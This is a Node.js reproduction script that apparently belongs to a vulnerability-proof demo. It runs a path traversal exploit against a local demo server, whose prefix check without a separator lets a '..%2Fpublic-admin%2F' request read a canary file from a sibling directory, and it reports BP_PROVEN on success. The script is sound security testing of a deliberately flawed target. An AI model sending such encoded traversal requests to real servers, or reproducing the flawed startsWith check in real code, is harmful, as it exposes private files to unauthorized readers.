// burdenproof demo repro, Case 2 (single-file bug): GET /static/* prefix check without a separator.
// src/routes/static.js checks `filePath.startsWith(root)` where root = data/public, so a path that
// resolves to the sibling directory data/public-admin passes the check and is served.
// Usage: node case2-single-file.mjs [targetDir]   (default: cwd if it is the target, else ../../demo-target)
// Prints BP_PROVEN and exits 0 when the canary from data/public-admin/session.json is served.
import http from "node:http";
import { existsSync } from "node:fs";
import path from "node:path";
import { fileURLToPath, pathToFileURL } from "node:url";

const here = path.dirname(fileURLToPath(import.meta.url));
const target = path.resolve(
  process.argv[2] ?? (existsSync("src/server.js") ? process.cwd() : path.join(here, "..", "..", "demo-target")),
);
const CANARY = "BP-CANARY-PUBLIC-ADMIN-6c1d";

function get(base, rawPath) {
  const { hostname, port } = new URL(base);
  return new Promise((resolve, reject) => {
    const req = http.request({ host: hostname, port, path: rawPath, method: "GET" }, (res) => {
      let text = "";
      res.setEncoding("utf8");
      res.on("data", (c) => (text += c));
      res.on("end", () => resolve({ status: res.statusCode, text }));
    });
    req.on("error", reject);
    req.end();
  });
}

const { startServer } = await import(pathToFileURL(path.join(target, "src", "server.js")).href);
const app = await startServer({ port: 0, host: "127.0.0.1" });
try {
  // Control: a plain escape out of the public root is refused (the guard does work for this).
  const control = await get(app.url, "/static/..%2Ftenants.json");
  // Exploit: `..%2F` stays inside one path segment through URL parsing, decodes to `../`, and
  // data/public-admin/session.json still "starts with" data/public.
  const res = await get(app.url, "/static/..%2Fpublic-admin%2Fsession.json");
  console.log(`control GET /static/..%2Ftenants.json -> ${control.status}`);
  console.log(`exploit GET /static/..%2Fpublic-admin%2Fsession.json -> ${res.status}`);
  if (control.status === 403 && res.status === 200 && res.text.includes(CANARY)) {
    console.log(`leaked: ${CANARY}`);
    console.log("BP_PROVEN");
    process.exitCode = 0;
  } else {
    console.log("BP_NOT_PROVEN");
    process.exitCode = 1;
  }
} finally {
  await app.close();
}
